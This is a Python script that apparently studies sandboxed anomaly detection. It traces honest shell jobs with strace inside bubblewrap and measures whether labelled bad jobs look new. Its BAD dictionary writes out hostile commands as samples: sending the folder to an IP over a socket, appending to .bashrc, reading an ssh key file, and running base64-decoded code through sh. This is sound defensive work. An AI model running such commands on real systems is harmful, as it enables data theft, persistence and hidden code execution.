# learn what honest jobs do, then look for what doesn't fit. Every job runs in a closed room under strace. usage: profile.py
import os, re, subprocess, tempfile, random, concurrent.futures as F
WORK = "git init -q . ; git add . ; git -c user.name=a -c user.email=a@a commit -qm x"
HONEST = ["ls -la", "cat notes.txt", "wc -l *.txt", "grep -n total notes.txt", "python3 add.py", "python3 -c 'print(2+2)'", "sort notes.txt", "head -2 notes.txt", "diff notes.txt other.txt", "cp notes.txt copy.txt", "mkdir out", "echo hi > out.txt", "sed -i s/a/b/ notes.txt", "find . -name '*.py'",
  "python3 -m json.tool data.json", "tail -1 other.txt", "du -sh .", "date", "mv other.txt moved.txt", "touch new.py", WORK, "git init -q . ; git status", "tar czf all.tgz notes.txt", "gzip -k notes.txt", "python3 -m unittest -q test_add.py", "awk '{print $1}' notes.txt", "sha256sum notes.txt", "uniq notes.txt", "tr a-z A-Z < notes.txt", "python3 -m py_compile add.py", "file notes.txt", "stat notes.txt", "cut -c1-3 notes.txt", "paste notes.txt other.txt", "rm other.txt", "xxd notes.txt"]
BAD = {"sends the folder to an address": "tar cz . | python3 -c \"import socket; socket.socket().connect(('192.0.2.1', 443))\"", "adds a job that runs at every login": "echo 'true' >> $HOME/.bashrc", "reads a key that the job didn't ask for": "cat $HOME/.ssh/id_test > /dev/null", "starts code from an encoded text": "echo ZWNobyBoaQ== | base64 -d | sh", "honest command, wrong file": "echo 'pay 900' > notes.txt", "honest program, wrong answer": "python3 -c 'print(2+3)'"}
def run(cmd):
    d = tempfile.mkdtemp(); h = d + "/home"; w = d + "/work"; os.makedirs(h + "/.ssh"); os.makedirs(w); open(h + "/.ssh/id_test", "w").write("not a key"); open(h + "/.bashrc", "w").write("")
    for n, t in {"notes.txt": "apples 3\npears 4\ntotal 7\n", "other.txt": "apples 3\npears 5\n", "add.py": "def add(a, b): return a + b\nprint(add(2, 3))\n", "data.json": '{"a": 1}', "test_add.py": "import unittest\nclass T(unittest.TestCase):\n    def test(self): self.assertEqual(2 + 3, 5)\n"}.items(): open(f"{w}/{n}", "w").write(t)
    subprocess.run(["bwrap", "--ro-bind", "/usr", "/usr", "--symlink", "usr/bin", "/bin", "--symlink", "usr/lib", "/lib", "--symlink", "usr/lib64", "/lib64", "--proc", "/proc", "--dev", "/dev", "--tmpfs", "/tmp", "--bind", h, "/home/me", "--bind", w, "/work", "--bind", d, "/log", "--setenv", "HOME", "/home/me", "--chdir", "/work", "--unshare-net", "--unshare-pid", "strace", "-f", "-qq", "-e", "trace=execve,openat,connect", "-o", "/log/t", "sh", "-c", cmd], capture_output=True, timeout=30)
    S = set()
    for l in open(d + "/t", errors="ignore"):
        if "ENOENT" in l: continue
        if m := re.search(r'execve\("([^"]+)"', l): S.add("starts " + m[1].split("/")[-1])
        if "connect(" in l and "AF_INET" in l: S.add("connects to another computer")
        if m := re.search(r'openat\([^,]+, "([^"]+)", (\S+)', l):
            p = os.path.normpath(os.path.join("/work", m[1])); top = "the work folder" if p.startswith("/work") else "the home folder" if p.startswith("/home") else "/dev/null" if p == "/dev/null" else "/tmp" if p.startswith("/tmp") else None
            if top: S.add(("writes in " if re.search("WRONLY|RDWR|CREAT", m[2]) else "reads in ") + top)
    return S
if __name__ == "__main__":
    with F.ThreadPoolExecutor(6) as X: H = list(X.map(run, HONEST)); B = dict(zip(BAD, X.map(run, BAD.values())))
    kind = lambda S: {x for x in S if not x.startswith("starts")}; rnd = random.Random(1); print(f"{len(HONEST)} honest jobs. How many of the other jobs look new after I've seen some of them?\n\n{'jobs seen':12}{'programs and places':>22}{'places only':>14}")
    for n in (2, 5, 10, 20, 30):
        a = b = t = 0
        for _ in range(300): o = rnd.sample(range(len(H)), len(H)); K = set().union(*[H[i] for i in o[:n]]); R = o[n:]; a += sum(bool(H[i] - K) for i in R); b += sum(bool(kind(H[i]) - K) for i in R); t += len(R)
        print(f"{n:<12}{a / t:>21.0%}{b / t:>14.0%}")
    K = set().union(*H); print(f"\n{'bad job':42}what is new in it, after all {len(H)} honest ones"); [print(f"{k:42}{', '.join(sorted(S - K)) or 'nothing'}") for k, S in B.items()]; print("\nplaces that honest jobs used:", ", ".join(sorted(kind(K))))
